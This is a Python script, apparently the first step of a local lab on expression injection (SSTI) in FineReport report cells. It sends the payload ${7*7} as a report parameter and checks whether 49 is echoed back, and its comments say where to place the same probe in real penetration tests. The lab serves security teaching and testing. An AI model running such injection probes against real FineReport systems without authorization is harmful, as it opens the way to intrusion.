"""L1 · 探测：先确认 ${} 里的表达式真的会被算出来

帆软报表单元格支持 ${参数} 语法。如果用户输入被拼进了表达式源码，
最直接的信号就是算术表达式被求值 —— 输入 7*7，看回显是不是 49。

这一步不读文件、不执行命令，纯数学，安全且无副作用。
真实渗透里对应的动作是：在报表参数、图表标题、导出文件名这些地方
丢 ${7*7}，观察回显里有没有出现 49。

跑法：python3 01_probe.py
"""

import sys

from _util import VULN, cell, report

PAYLOAD = "7*7"


def main():
    print("L1 · 表达式注入探测\n")
    print("  参数: %s" % PAYLOAD)
    print("  请求: %s/report?name=sales&param=%s\n" % (VULN, PAYLOAD))

    d = report(VULN, PAYLOAD)
    value = cell(d.get("rendered", ""))
    print("  服务端回显：")
    print("    label=%s  mode=%s" % (d.get("label", ""), d.get("mode", "")))
    print("    注入单元格的计算结果: %s" % value)

    if "49" not in value:
        print("\n[-] 没看到 49。检查容器是否起来：docker logs finereport-ssti-app",
              file=sys.stderr)
        return 1

    print("\n[+] 回显里出现 49，说明 ${...} 被当成表达式求值了。")
    print("    这就是 SSTI 的入口：接下来能往里塞什么，取决于引擎暴露了哪些能力。\n")
    return 0


if __name__ == "__main__":
    sys.exit(main())
